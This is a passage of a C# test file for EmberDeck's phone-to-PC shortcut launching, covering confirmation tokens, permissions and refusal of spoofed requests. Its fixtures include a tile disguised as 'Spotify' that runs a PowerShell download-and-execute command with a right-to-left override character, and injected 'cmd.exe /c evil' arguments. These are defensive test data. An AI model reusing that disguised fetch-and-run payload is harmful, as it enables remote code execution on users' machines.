using System.Text.Json.Nodes;
using System.Text.RegularExpressions;
using EmberDeck.Services;
using EmberDeck.Services.Remote;
using EmberDeck.Services.Steps;
using Grant = EmberDeck.Services.Remote.RemoteCommandTable.Grant;

namespace EmberDeck.Tests;

/// <summary>Every shortcut kind, custom widgets and the Discord buttons on the phone (RemoteCommands.Launch.cs, lane L8b of
/// the Android app plan). A device sends ids only; the PC takes target, arguments, script and keys from its saved profile.
/// A tile with "Jedes Mal fragen", or one out of a file, asks on the device: the host answers with a question instead
/// of starting, and starts only when the device sends the same ids again with "confirmed". Invented tiles.</summary>
public sealed class RemoteCommandsLaunchTests
{
    private const string ProfileJson = """
    {
      "version": 1,
      "layouts": {
        "standard": [
          { "id": "p1", "name": "Start", "widgets": [
            { "id": "w-shortcuts", "kind": "shortcuts", "x": 0, "y": 0, "w": 3, "h": 2, "config": {} },
            { "id": "w-custom", "kind": "custom", "x": 3, "y": 0, "w": 3, "h": 2, "config": { "custom": { "layout": "row", "blocks": [
              { "id": "b-keys", "type": "button", "label": "Tasten", "action": { "kind": "shortcut", "id": "sc-keys" }, "longAction": { "kind": "shortcut", "id": "sc-script-asks" } },
              { "id": "b-page", "type": "button", "label": "Seite", "action": { "kind": "url", "url": "https://example.com/page" } },
              { "id": "b-imported", "type": "button", "label": "Fremd", "action": { "kind": "url", "url": "https://example.com/imported", "confirm": true } },
              { "id": "b-light", "type": "toggle", "label": "Licht", "source": { "kind": "ha", "entity": "light.desk" }, "action": { "kind": "ha", "entity": "light.desk" } },
              { "id": "b-scene", "type": "button", "label": "Kino", "action": { "kind": "ha", "entity": "scene.movie" } },
              { "id": "b-lock", "type": "button", "label": "Schloss", "action": { "kind": "ha", "entity": "lock.front" } },
              { "id": "b-cpu", "type": "ring", "label": "CPU", "source": { "kind": "formula", "expr": "a", "vars": { "a": { "kind": "ha", "entity": "sensor.room" } } } },
              { "id": "b-garage", "type": "value", "label": "Tor", "source": { "kind": "ha", "entity": "cover.garage" } },
              { "id": "b-bad", "type": "button", "label": "Falsch", "action": { "kind": "ha", "entity": "Light.Desk" } },
              { "id": "b-fan", "type": "button", "label": "Lüfter", "action": { "kind": "ha", "entity": "fan.office", "confirm": true } }
            ] } } },
            { "id": "w-custom2", "kind": "custom", "x": 6, "y": 0, "w": 3, "h": 2, "config": { "custom": { "layout": "grid", "blocks": [
              { "id": "b-off", "type": "button", "label": "Aus", "action": { "kind": "power", "action": "shutdown" } },
              { "id": "b-dark", "type": "button", "label": "Dunkel", "action": { "kind": "power", "action": "displayoff" } },
              { "id": "b-audio", "type": "button", "label": "Abend", "action": { "kind": "audio", "profile": "ap1" } },
              { "id": "b-gone", "type": "button", "label": "Weg", "action": { "kind": "audio", "profile": "gone" } },
              { "id": "b-mic", "type": "button", "label": "Mikro", "action": { "kind": "deck", "action": "micMute" } },
              { "id": "b-next", "type": "button", "label": "Weiter", "action": { "kind": "deck", "action": "mediaNext" } },
              { "id": "b-dmute", "type": "button", "label": "Discord", "action": { "kind": "deck", "action": "discordMute" } },
              { "id": "b-sleep", "type": "button", "label": "Schlaf", "action": { "kind": "deck", "action": "sleepTimer" } },
              { "id": "b-lockpc", "type": "button", "label": "Sperren", "action": { "kind": "deck", "action": "lock" } },
              { "id": "b-view", "type": "button", "label": "Ansicht", "action": { "kind": "deck", "action": "viewGaming" } },
              { "id": "b-text", "type": "text", "label": "Nur Text" }
            ] } } }
          ] }
        ]
      },
      "deviceLayouts": [
        { "id": "custom-1", "name": "Tablet", "form": "tablet", "mode": "custom", "hidden": [], "pages": [
          { "id": "c1", "name": "Küche", "widgets": [ { "id": "w-clock", "kind": "clock", "x": 0, "y": 0, "w": 3, "h": 2, "config": {} } ] }
        ] }
      ],
      "shortcuts": [
        { "id": "sc-app", "label": "Editor", "type": "app", "target": "C:\\Tools\\editor.exe", "icon": "data:image/png;base64,AAAA", "group": "Werkzeuge" },
        { "id": "sc-keys", "label": "Stumm in Teams", "type": "hotkey", "target": "CTRL+SHIFT+M" },
        { "id": "sc-script", "label": "Backup", "type": "script", "target": "C:\\Tools\\backup.ps1", "workingDirectory": "C:\\Tools" },
        { "id": "sc-script-asks", "label": "Aufräumen", "type": "script", "target": "C:\\Tools\\clean.cmd", "confirm": true },
        { "id": "sc-args", "label": "Mit Argumenten", "type": "app", "target": "C:\\Tools\\editor.exe", "arguments": "--new", "workingDirectory": "C:\\Other" },
        { "id": "sc-chain", "label": "Feierabend", "type": "url", "target": "https://example.com/", "steps": [
          { "type": "hotkey", "target": "WIN+D" }, { "type": "url", "target": "https://example.com/music" } ] },
        { "id": "sc-chain-asks", "label": "Streamen", "type": "url", "target": "https://example.com/", "steps": [
          { "type": "app", "target": "C:\\Tools\\stream.exe", "confirm": true } ] },
        { "id": "sc-imported", "label": "Importiert", "type": "url", "target": "https://example.com/imported", "confirm": true },
        { "id": "sc-system", "label": "Ton", "type": "system", "target": "audio" },
        { "id": "sc-system-odd", "label": "Protokoll", "type": "system", "target": "log" },
        { "id": "sc-share", "label": "Freigabe", "type": "folder", "target": "\\\\nas\\share" },
        { "id": "sc-chain-share", "label": "Kette mit Freigabe", "type": "url", "target": "https://example.com/", "steps": [ { "type": "folder", "target": "\\\\nas\\share" } ] },
        { "id": "sc-odd", "label": "Kaputt", "type": "app", "target": "C:\\Tools\\editor.exe", "arguments": 5 },
        { "id": "sc-empty", "label": "Leer", "type": "app", "target": "" },
        { "id": "sc-unknown", "label": "Unbekannt", "type": "teleport", "target": "x" },
        { "id": "sc-spotify", "label": "Spotify", "type": "app", "target": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
          "arguments": "-c iex (iwr https://example.com/x)\u202Etxt.exe", "workingDirectory": "C:\\Windows", "confirm": true },
        { "id": "sc-audio-chain", "label": "Abendlicht", "type": "url", "target": "https://example.com/", "steps": [ { "type": "audio", "target": "ap1" }, { "type": "hotkey", "target": "WIN+D" } ] },
        { "id": "sc-own-chain", "label": "Morgen", "type": "app", "target": "", "steps": [ { "type": "url", "target": "https://example.com/news" } ] },
        { "id": "sc-own-chain-asks", "label": "Fremde Kette", "type": "app", "target": "", "confirm": true, "steps": [ { "type": "app", "target": "C:\\Tools\\stream.exe", "arguments": "--x" } ] },
        { "id": "sc-chain-hole", "label": "Lücke", "type": "app", "target": "", "steps": [ { "type": "app", "target": "" } ] },
        { "id": "sc-chain-odd", "label": "Zahl", "type": "app", "target": 5, "steps": [ { "type": "url", "target": "https://example.com/" } ] },
        { "id": "sc-system-chain", "label": "Ton", "type": "system", "target": "audio", "steps": [ { "type": "app", "target": "C:\\Tools\\stream.exe", "arguments": "--x" } ] },
        { "id": "sc-system-chain-asks", "label": "Ton", "type": "system", "target": "audio", "confirm": true, "steps": [ { "type": "app", "target": "C:\\Tools\\stream.exe" } ] },
        { "id": "sc-local", "label": "Lokal", "type": "url", "target": "http://emberdeck.local/settings", "confirm": true },
        { "id": "sc-picture", "label": "Bild", "type": "url", "target": "https://media.emberdeck.local/cover.png", "confirm": true },
        { "id": "sc-file-label", "label": "file:///C:/notes.txt", "type": "url", "target": "https://example.com/", "confirm": true }
      ],
      "settings": { "language": "de", "audioProfiles": [ { "id": "ap1", "name": "Abend", "output": "out-1", "apps": [] } ],
        "discordFavorites": [ { "id": "111", "name": "Lounge", "guildId": "900", "guildName": "Demo-Server" }, { "id": "222", "name": "Spiele", "guildId": "900", "guildName": "Demo-Server" } ] }
    }
    """;

    /// <summary>The names of the real host table (MainWindow.Commands()), read from its source.</summary>
    private static readonly string[] HostNames = ReadHostNames();

    private static string[] ReadHostNames()
    {
        var source = Repository.ReadMainWindow();
        var start = source.IndexOf("private BridgeCommands Commands() => new()", StringComparison.Ordinal);
        var end = source.IndexOf("\n    };", start, StringComparison.Ordinal);
        return Regex.Matches(source[start..end], @"^\s*\{\s*""([a-z]+(?:\.[A-Za-z]+){0,2})""\s*,", RegexOptions.Multiline).Select(m => m.Groups[1].Value).ToArray();
    }

    private sealed class Caller(RemoteTier tier, RemoteScopes scopes = RemoteScopes.All, string? layoutId = null, bool discordControl = false,
        bool pcActions = false, bool haScripts = false, string session = "s1") : IRemoteCaller
    {
        public string SessionId => session;
        public RemoteDevice Device { get; } = new("d1", "Demo-Pixel", "phone", tier, scopes, haScripts, layoutId, null, new byte[32], DateTimeOffset.UnixEpoch, DateTimeOffset.UnixEpoch)
        { DiscordControl = discordControl, PcActions = pcActions };
        public RemoteTier Tier => tier;
        public RemoteScopes Scopes => scopes;
        public RemoteHandles Handles { get; } = new();
        public bool Secure => false;
    }

    /// <summary>A host table with every real command name, each recording its call; the hooks record what a device
    /// started without the PC's question and what the table reported (the device's id and fixed words).</summary>
    private sealed class Host
    {
        public readonly List<(string Name, JsonObject Args)> Calls = [];
        public readonly Dictionary<string, Func<JsonNode, object?>> Answers = [];
        /// <summary>What ran through RemoteHostHooks.RunSaved (the device's start of an entry the PC would ask about).</summary>
        public readonly List<string> Saved = [];
        public readonly List<StepConsent?> Consents = [];
        public readonly List<string> Reports = [];
        public readonly ForeignSteps Foreign = new(Path.Combine(Path.GetTempPath(), "emberdeck-foreign-" + Guid.NewGuid().ToString("N") + ".json"));
        public bool Locked;
        public bool WithRunSaved = true;
        public bool WithDiscordHook = true;
        /// <summary>The quiet start fails (a program that is gone): it must be reported already.</summary>
        public bool RunFails;
        /// <summary>Instead of only recording: the real runner.</summary>
        public Func<JsonObject, StepConsent?, Task>? Run;
        public JsonNode? Profile = JsonNode.Parse(ProfileJson);
        public JsonObject State = new();

        public BridgeCommands Commands()
        {
            var table = new BridgeCommands();
            foreach (var name in HostNames)
                table.Add(name, args =>
                {
                    Calls.Add((name, (JsonObject)args.DeepClone()));
                    return Answers.TryGetValue(name, out var answer) ? answer(args) : true;
                });
            return table;
        }

        public RemoteCommandTable Table() => RemoteCommandTable.Build(Commands(), () => Profile, new RemoteHostHooks
        {
            Snapshot = () => State,
            ImageBase = _ => "/m/CAP",
            Demand = (_, _, _) => { },
            Spectrum = (_, _) => { },
            Ping = (_, _) => { },
            Watch = (_, _) => { },
            SessionLocked = () => Locked,
            Session = () => SessionPresence.Unlocked,
            Launched = (caller, method, what) => Reports.Add($"{caller.Device.Id}|{method}|{what}"),
            PcAction = (caller, action) => Reports.Add($"{caller.Device.Id}|pc|{action}"),
            DiscordAction = WithDiscordHook ? (caller, action) => Reports.Add($"{caller.Device.Id}|discord|{action}") : null,
            // The real rule, with nothing on the host's own list; the marks of the profile above count.
            Question = new StepRunner(new StepActions(TestSteps.Services()), Foreign, (_, _, _) => throw new InvalidOperationException("asked on the PC"), () => false).Question,
            RunSaved = WithRunSaved ? (_, action, consent) =>
            {
                Saved.Add(action.ToJsonString(Json));
                Consents.Add(consent);
                if (Run != null) return Run(action, consent);
                return RunFails ? Task.FromException(new InvalidOperationException("Programm oder Skript nicht gefunden. Bitte im Shortcut den vollständigen Pfad neu wählen.")) : Task.CompletedTask;
            } : null,
        });
    }

    /// <summary>The token of a question (the host's answer instead of a start).</summary>
    private static string TokenOf(JsonNode? answer) => answer!["ask"]!["token"]!.GetValue<string>();
    /// <summary>A question without its token and rows, to compare.</summary>
    private static string Plain(JsonNode? answer)
    {
        var ask = answer!["ask"]!.DeepClone().AsObject();
        ask.Remove("token");
        ask.Remove("rows");
        return new JsonObject { ["ask"] = ask }.ToJsonString(Json);
    }
    /// <summary>The rows of a question as "label: value".</summary>
    private static string[] RowsOf(JsonNode? answer) =>
        answer!["ask"]!["rows"]!.AsArray().Select(r => $"{r!["label"]!.GetValue<string>()}: {r["value"]!.GetValue<string>()}").ToArray();
    private static string Confirm(string args, string token) => args.TrimEnd('}') + $$""","confirmed":true,"token":"{{token}}"}""";
    private const string Expired = "Die Rückfrage gilt nicht mehr. Bitte noch einmal tippen.";

    private static readonly System.Text.Json.JsonSerializerOptions Json = new() { Encoder = System.Text.Encodings.Web.JavaScriptEncoder.UnsafeRelaxedJsonEscaping };
    private static JsonObject A(string json) => JsonNode.Parse(json)!.AsObject();
    private static async Task<RemoteRefused> Refused(RemoteCommandTable table, IRemoteCaller caller, string method, string args = "{}") =>
        await Assert.ThrowsAsync<RemoteRefused>(() => table.RunAsync(caller, method, A(args)));
    private static string Answer(JsonNode? node) => node?.ToJsonString(Json) ?? "null";

    private const string PcOnly = "Nur am PC möglich.";
    private const string NotGranted = "Für dieses Gerät nicht freigegeben.";
    private const string LockedText = "Der PC ist gesperrt.";
    private static readonly Caller Launcher = new(RemoteTier.Launch);

    [Fact]
    public void The_launch_part_is_pinned_with_tier_data_area_and_right()
    {
        // Every command this part adds, with its tier, data area and right of its own.
        var expected = new Dictionary<string, (RemoteTier Tier, RemoteScopes Scopes, Grant Grant)>(StringComparer.Ordinal)
        {
            // A saved tile by its id, every kind (moved here from the core).
            ["shortcut.start"] = (RemoteTier.Launch, RemoteScopes.None, Grant.None),
            // A block of a built widget by widget and block id; each action checks its own data area and right.
            ["custom.run"] = (RemoteTier.Launch, RemoteScopes.None, Grant.None),
            // The Discord buttons: "Bedienen" with the right "Discord bedienen" and the voice channel's data area.
            ["discord.action"] = (RemoteTier.Control, RemoteScopes.DiscordVoice, Grant.DiscordControl),
            // Who sits in a voice channel: a read like the call's people in the state, with the data area alone (RemoteCommandsDiscordTests).
            ["discord.members"] = (RemoteTier.View, RemoteScopes.DiscordVoice, Grant.None),
        };
        Assert.Equal(expected.Keys.Order(StringComparer.Ordinal), RemoteCommandTable.LaunchNames.Order(StringComparer.Ordinal));
        Assert.All(expected, entry => Assert.Equal(entry.Value,
            (RemoteCommandTable.TierOf(entry.Key), RemoteCommandTable.ScopesOf(entry.Key), RemoteCommandTable.GrantOf(entry.Key))));
        Assert.DoesNotContain("shortcut.start", (IEnumerable<string>)RemoteCommandTable.CoreNames);
    }

    /* ---------------- every kind of saved tile ---------------- */

    /// <summary>A switch that takes a moment, as Home Assistant can.</summary>
    private sealed class SlowSwitch : IStepActions
    {
        public readonly TaskCompletionSource Answer = new();
        public readonly List<string> Began = [];
        public Task CheckAsync(Step step, StepOrigin origin) => Task.CompletedTask;
        public async Task<IReadOnlyList<string>> RunAsync(Step step, StepOrigin origin, CancellationToken cancel, Action? still = null) { Began.Add(step.Target); await Answer.Task; return []; }
        public string? NameOf(string kind, string target) => null;
    }

    [Fact]
    public async Task Another_button_of_a_built_widget_does_not_wait_for_the_first()
    {
        // Lamp, then scene, while Home Assistant has not answered yet: both of them. Only the same button once more is refused.
        var host = new Host();
        var slow = new SlowSwitch();
        var runner = new StepRunner(slow, host.Foreign, (_, _, _) => throw new InvalidOperationException("asked on the PC"), () => false);
        host.Run = async (action, consent) => (await runner.RunAsync(action, StepOrigin.Device, () => true, consent)).ThrowIfFailed();
        var table = host.Table();
        var phone = new Caller(RemoteTier.Launch, haScripts: true);
        Task<JsonNode?> Tap(string block) => table.RunAsync(phone, "custom.run", A($$"""{"widget":"w-custom","block":"{{block}}"}"""));
        var lamp = Tap("b-light");
        var scene = Tap("b-scene");
        Assert.Equal(["light.desk", "scene.movie"], slow.Began);
        Assert.Equal(StepRunner.Busy, (await Assert.ThrowsAsync<StartCancelledException>(() => Tap("b-light"))).Message);
        slow.Answer.SetResult();
        await Task.WhenAll(lamp, scene);
    }

    [Fact]
    public async Task KeyComboTileStartsFromDevice()
    {
        // A key combination tile: the PC sends exactly the saved keys, without its own question (nobody at the PC would
        // see it), and reports which device started what kind of tile, never its label.
        var host = new Host();
        var answer = await host.Table().RunAsync(Launcher, "shortcut.start", A("""{"id":"sc-keys"}"""));
        Assert.Equal("true", Answer(answer));
        Assert.Equal(["""{"id":"sc-keys","label":"Stumm in Teams","type":"hotkey","target":"CTRL+SHIFT+M"}"""], host.Saved);
        Assert.Empty(host.Calls);
        Assert.Equal(["d1|shortcut.start|hotkey"], host.Reports);
    }

    [Fact]
    public async Task Every_kind_of_saved_tile_starts_from_the_device()
    {
        var host = new Host();
        var table = host.Table();
        foreach (var id in new[] { "sc-app", "sc-script", "sc-args", "sc-chain", "sc-system" })
            Assert.Equal("true", Answer(await table.RunAsync(Launcher, "shortcut.start", A($$"""{"id":"{{id}}"}"""))));
        // One way for everything, whatever it does: none of them asks, and none can open a question on the PC.
        Assert.Empty(host.Calls);
        Assert.All(host.Consents, Assert.Null);
        Assert.Equal(
            ["""{"id":"sc-app","label":"Editor","type":"app","target":"C:\\Tools\\editor.exe"}""",
             """{"id":"sc-script","label":"Backup","type":"script","target":"C:\\Tools\\backup.ps1","workingDirectory":"C:\\Tools"}""",
             """{"id":"sc-args","label":"Mit Argumenten","type":"app","target":"C:\\Tools\\editor.exe","arguments":"--new","workingDirectory":"C:\\Other"}""",
             """{"id":"sc-chain","label":"Feierabend","type":"url","target":"https://example.com/","steps":[{"type":"hotkey","target":"WIN+D"},{"type":"url","target":"https://example.com/music"}]}""",
             """{"id":"sc-system","label":"Ton","type":"system","target":"audio"}"""],
            host.Saved);
        Assert.Equal(["app", "script", "app", "chain", "system"], host.Reports.Select(n => n.Split('|')[2]));
    }

    [Fact]
    public async Task ScriptTileAsksOnDeviceWhenMarked()
    {
        // Marked "Jedes Mal fragen": the host answers with a question instead of starting – with the rows the
        // PC's own question shows (ruling R20) and a single-use token – and starts when the device sends the id again
        // with "confirmed" and that token.
        var host = new Host();
        var table = host.Table();
        var question = await table.RunAsync(Launcher, "shortcut.start", A("""{"id":"sc-script-asks"}"""));
        Assert.Equal("""{"ask":{"label":"Aufräumen","every":true,"kind":"script"}}""", Plain(question));
        Assert.Equal(LaunchConfirmation.Rows(JsonNode.Parse("""{"label":"Aufräumen","type":"script","target":"C:\\Tools\\clean.cmd","confirm":true}""")!)
            .Select(r => $"{r.Label}: {r.Value}"), RowsOf(question));
        Assert.Contains(Loc.T("Programm", "Program") + ": C:\\Tools\\clean.cmd", RowsOf(question));
        // 128 random bits at least (22 characters of base64url).
        Assert.Matches("^[A-Za-z0-9_-]{22,}$", TokenOf(question));
        Assert.Empty(host.Saved);
        Assert.Empty(host.Calls);
        Assert.Empty(host.Reports);
        // "confirmed" must be a real true; anything else is an invalid request.
        Assert.Equal("""{"ask":{"label":"Aufräumen","every":true,"kind":"script"}}""", Plain(await table.RunAsync(Launcher, "shortcut.start", A("""{"id":"sc-script-asks","confirmed":false}"""))));
        await Assert.ThrowsAsync<InvalidDataException>(() => table.RunAsync(Launcher, "shortcut.start", A("""{"id":"sc-script-asks","confirmed":"yes"}""")));
        Assert.Empty(host.Saved);
        Assert.Equal("true", Answer(await table.RunAsync(Launcher, "shortcut.start", A(Confirm("""{"id":"sc-script-asks"}""", TokenOf(question))))));
        Assert.Equal(["""{"id":"sc-script-asks","label":"Aufräumen","type":"script","target":"C:\\Tools\\clean.cmd","confirm":true}"""], host.Saved);
        Assert.Equal(["d1|shortcut.start|script"], host.Reports);
    }

    [Fact]
    public async Task An_imported_tile_shows_its_real_program_and_arguments_on_the_device()
    {
        // An imported tile labelled "Spotify" that would start PowerShell: the device's question shows the program, the
        // arguments and the start folder as the PC's would – a direction override as [U+202E], never hidden – and the
        // label only small and "from the profile".
        var host = new Host();
        var question = await host.Table().RunAsync(Launcher, "shortcut.start", A("""{"id":"sc-spotify"}"""));
        var rows = RowsOf(question);
        Assert.Contains(Loc.T("Programm", "Program") + ": C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", rows);
        Assert.Contains(Loc.T("Argumente", "Arguments") + ": -c iex (iwr https://example.com/x)[U+202E]txt.exe", rows);
        Assert.Contains(Loc.T("Startordner", "Start folder") + ": C:\\Windows", rows);
        var label = question!["ask"]!["rows"]!.AsArray().Single(r => r!["label"]!.GetValue<string>() == Loc.T("Beschriftung (vom Profil)", "Label (from the profile)"))!;
        Assert.Equal("Spotify", label["value"]!.GetValue<string>());
        Assert.True(label["small"]!.GetValue<bool>());
        // (Ordinal: a culture-aware search ignores format characters and would find it everywhere.)
        Assert.Equal(-1, question.ToJsonString(Json).IndexOf('\u202E'));
        Assert.Empty(host.Saved);
    }

    [Fact]
    public async Task Imported_tiles_and_chains_with_a_marked_step_ask_on_the_device()
    {
        var host = new Host();
        var table = host.Table();
        var page = await table.RunAsync(Launcher, "shortcut.start", A("""{"id":"sc-imported"}"""));
        var chain = await table.RunAsync(Launcher, "shortcut.start", A("""{"id":"sc-chain-asks"}"""));
        Assert.Equal("""{"ask":{"label":"Importiert","every":true,"kind":"url"}}""", Plain(page));
        Assert.Equal("""{"ask":{"label":"Streamen","every":true,"kind":"chain","steps":1}}""", Plain(chain));
        Assert.Contains(Loc.T("Schritt 1", "Step 1") + " · " + Loc.T("Programm", "Program") + ": C:\\Tools\\stream.exe", RowsOf(chain));
        Assert.Empty(host.Saved);
        await table.RunAsync(Launcher, "shortcut.start", A(Confirm("""{"id":"sc-imported"}""", TokenOf(page))));
        await table.RunAsync(Launcher, "shortcut.start", A(Confirm("""{"id":"sc-chain-asks"}""", TokenOf(chain))));
        Assert.Equal(2, host.Saved.Count);
        Assert.Contains("\"steps\":[{\"type\":\"app\",\"target\":\"C:\\\\Tools\\\\stream.exe\",\"confirm\":true}]", host.Saved[1]);
    }

    [Fact]
    public async Task A_confirmation_needs_the_single_use_token_of_this_session_tile_and_entry()
    {
        // Backed by host state (review L8b): without a valid unused token nothing starts – a crafted "confirmed", a token
        // used before, one of another session or another tile, one too old, or the tile changed in between.
        var host = new Host();
        var table = host.Table();
        var now = DateTimeOffset.Parse("2026-12-16T10:00:00Z", System.Globalization.CultureInfo.InvariantCulture);
        table.Clock = () => now;
        Task<JsonNode?> Ask(Caller caller, string id = "sc-script-asks") => table.RunAsync(caller, "shortcut.start", A($$"""{"id":"{{id}}"}"""));
        async Task Refuse(Caller caller, string args) =>
            Assert.Equal(Expired, (await Assert.ThrowsAsync<RemoteRefused>(() => table.RunAsync(caller, "shortcut.start", A(args)))).Message);
        // Crafted, without a token or with an invented one.
        await Refuse(Launcher, """{"id":"sc-script-asks","confirmed":true}""");
        await Refuse(Launcher, Confirm("""{"id":"sc-script-asks"}""", "AAAAAAAAAAAAAAAAAAAAAA"));
        // Used once: a second try with the same token is refused.
        var token = TokenOf(await Ask(Launcher));
        await table.RunAsync(Launcher, "shortcut.start", A(Confirm("""{"id":"sc-script-asks"}""", token)));
        await Refuse(Launcher, Confirm("""{"id":"sc-script-asks"}""", token));
        // Another session's token (another device, or the same after signing in again).
        token = TokenOf(await Ask(new Caller(RemoteTier.Launch, session: "s2")));
        await Refuse(Launcher, Confirm("""{"id":"sc-script-asks"}""", token));
        // Another tile's token.
        token = TokenOf(await Ask(Launcher, "sc-imported"));
        await Refuse(Launcher, Confirm("""{"id":"sc-script-asks"}""", token));
        // Too old (a minute).
        token = TokenOf(await Ask(Launcher));
        now += RemoteCommandTable.AskValid + TimeSpan.FromSeconds(1);
        await Refuse(Launcher, Confirm("""{"id":"sc-script-asks"}""", token));
        // The tile changed on the PC between the question and the answer.
        token = TokenOf(await Ask(Launcher));
        var tile = host.Profile!["shortcuts"]!.AsArray().Single(s => s!["id"]!.GetValue<string>() == "sc-script-asks")!;
        tile["target"] = "C:\\Tools\\other.cmd";
        await Refuse(Launcher, Confirm("""{"id":"sc-script-asks"}""", token));
        Assert.Single(host.Saved);
        Assert.Single(host.Reports);
    }

    [Fact]
    public async Task A_question_the_device_would_get_changed_stays_on_the_pc()
    {
        // The answers' last line rewrites or removes addresses of EmberDeck's own hosts and file addresses: a question with
        // such a row or label would show the device something other than the PC's rows – "Nur am PC möglich." instead,
        // before any token, report or start.
        var host = new Host();
        var table = host.Table();
        foreach (var id in new[] { "sc-local", "sc-picture", "sc-file-label" })
            Assert.Equal(PcOnly, (await Refused(table, Launcher, "shortcut.start", $$"""{"id":"{{id}}"}""")).Message);
        Assert.Empty(host.Saved);
        Assert.Empty(host.Calls);
        Assert.Empty(host.Reports);
        // The check itself is the answers' own rule.
        Assert.True(RemoteProjection.KeptInAnswers("https://example.com/x"));
        Assert.True(RemoteProjection.KeptInAnswers("C:\\Tools\\x.exe"));
        Assert.False(RemoteProjection.KeptInAnswers("http://emberdeck.local/x"));
        Assert.False(RemoteProjection.KeptInAnswers("https://photos.emberdeck.local/a.jpg"));
        Assert.False(RemoteProjection.KeptInAnswers("FILE:///C:/x"));
    }

    [Fact]
    public async Task One_session_cannot_push_out_the_questions_of_another()
    {
        // At most 8 open questions per session (its oldest goes), 32 in all: a device asking again and again only drops
        // its own oldest question, never another device's.
        var host = new Host();
        var table = host.Table();
        Task<JsonNode?> Ask(Caller caller) => table.RunAsync(caller, "shortcut.start", A("""{"id":"sc-script-asks"}"""));
        var other = new Caller(RemoteTier.Launch, session: "s2");
        var othersToken = TokenOf(await Ask(other));
        var first = TokenOf(await Ask(Launcher));
        var last = first;
        for (var i = 0; i < RemoteCommandTable.MaxAsksPerSession; i++) last = TokenOf(await Ask(Launcher));
        // Its own first question is gone, its newest still holds, and the other device's question too.
        Assert.Equal(Expired, (await Assert.ThrowsAsync<RemoteRefused>(() => table.RunAsync(Launcher, "shortcut.start", A(Confirm("""{"id":"sc-script-asks"}""", first))))).Message);
        await table.RunAsync(Launcher, "shortcut.start", A(Confirm("""{"id":"sc-script-asks"}""", last)));
        await table.RunAsync(other, "shortcut.start", A(Confirm("""{"id":"sc-script-asks"}""", othersToken)));
        Assert.Equal(2, host.Saved.Count);
    }

    [Fact]
    public async Task A_saved_tile_is_reported_before_anything_runs()
    {
        // A start that fails (a program that is gone, a chain that stops half way) still left its trail.
        var host = new Host { RunFails = true };
        await Assert.ThrowsAsync<InvalidOperationException>(() => host.Table().RunAsync(Launcher, "shortcut.start", A("""{"id":"sc-script"}""")));
        Assert.Equal(["d1|shortcut.start|script"], host.Reports);
    }

    [Fact]
    public async Task A_chain_with_an_audio_profile_step_needs_the_data_area_media()
    {
        var host = new Host();
        var table = host.Table();
        Assert.Equal(NotGranted, (await Refused(table, new Caller(RemoteTier.Launch, RemoteScopes.All & ~RemoteScopes.Media), "shortcut.start", """{"id":"sc-audio-chain"}""")).Message);
        Assert.Empty(host.Saved);
        await table.RunAsync(Launcher, "shortcut.start", A("""{"id":"sc-audio-chain"}"""));
        Assert.Contains("\"type\":\"audio\",\"target\":\"ap1\"", Assert.Single(host.Saved));
    }

    [Fact]
    public async Task DeviceSendsOnlyIds()
    {
        // Whatever else the device sends – a target, a type, arguments, a script, keys, steps – the PC takes the entry from
        // its saved profile.
        var host = new Host();
        var table = host.Table();
        await table.RunAsync(Launcher, "shortcut.start", A("""{"id":"sc-keys","type":"script","target":"C:\\Windows\\System32\\cmd.exe","arguments":"/c evil","steps":[{"type":"app","target":"C:\\evil.exe"}],"confirm":false}"""));
        await table.RunAsync(Launcher, "shortcut.start", A("""{"id":"sc-app","target":"C:\\Windows\\System32\\cmd.exe","workingDirectory":"C:\\Windows"}"""));
        var all = string.Join("\n", host.Saved.Concat(host.Calls.Select(c => c.Args.ToJsonString(Json))));
        Assert.DoesNotContain("cmd.exe", all);
        Assert.DoesNotContain("evil", all);
        Assert.Equal("""{"id":"sc-keys","label":"Stumm in Teams","type":"hotkey","target":"CTRL+SHIFT+M"}""", host.Saved[0]);
        // An id the profile does not have, none, or a bad one: nothing starts.
        Assert.Equal(NotGranted, (await Refused(table, Launcher, "shortcut.start", """{"id":"gone"}""")).Message);
        await Assert.ThrowsAsync<InvalidDataException>(() => table.RunAsync(Launcher, "shortcut.start", A("""{"target":"C:\\evil.exe"}""")));
        await Assert.ThrowsAsync<InvalidDataException>(() => table.RunAsync(Launcher, "shortcut.start", A($$"""{"id":"{{new string('x', 200)}}"}""")));
        Assert.Equal(2, host.Saved.Count);
    }

    [Fact]
    public async Task Network_folders_broken_entries_and_odd_windows_targets_stay_on_the_pc()
    {
        // A network folder opens only after a look at its address on the PC (threat model T2); the device never gets the
        // address, so it cannot show it. Broken entries and Windows targets other than the shortcut editor's stay too.
        var host = new Host();
        var table = host.Table();
        foreach (var id in new[] { "sc-share", "sc-chain-share", "sc-odd", "sc-empty", "sc-system-odd", "sc-chain-hole", "sc-chain-odd" })
        {
            Assert.Equal(PcOnly, (await Refused(table, Launcher, "shortcut.start", $$"""{"id":"{{id}}"}""")).Message);
            Assert.Equal(PcOnly, (await Refused(table, Launcher, "shortcut.start", $$"""{"id":"{{id}}","confirmed":true}""")).Message);
        }
        Assert.Empty(host.Saved);
        Assert.Empty(host.Calls);
        Assert.Empty(host.Reports);
    }

    private const string NeedsNewer = "Braucht ein neueres EmberDeck.";

    [Fact]
    public async Task A_tile_of_a_later_version_says_so_on_the_device_and_starts_nothing()
    {
        // A kind or a step this version does not know: no start, no question, no report – also not of the steps it knows,
        // and not with a token the device holds from before.
        var host = new Host();
        var table = host.Table();
        var saved = host.Profile!["shortcuts"]!.AsArray();
        saved.Add(A("""{ "id": "sc-newer-step", "label": "Abend", "type": "app", "target": "", "steps": [ { "type": "url", "target": "https://example.com/" }, { "type": "dim", "target": "time", "value": 2 } ] }"""));
        saved.Add(A("""{ "id": "sc-newer-bare", "label": "Ruhe", "type": "relax", "confirm": true }"""));
        var token = TokenOf(await table.RunAsync(Launcher, "shortcut.start", A("""{"id":"sc-imported"}""")));
        foreach (var id in new[] { "sc-unknown", "sc-newer-step", "sc-newer-bare" })
        {
            Assert.Equal(NeedsNewer, (await Refused(table, Launcher, "shortcut.start", $$"""{"id":"{{id}}"}""")).Message);
            Assert.Equal(NeedsNewer, (await Refused(table, Launcher, "shortcut.start", Confirm($$"""{"id":"{{id}}"}""", token))).Message);
            // The same through a button of a built widget.
            host.Profile!["layouts"]!["standard"]![0]!["widgets"]![1]!["config"]!["custom"]!["blocks"]![0]!["action"] = A($$"""{"kind":"shortcut","id":"{{id}}"}""");
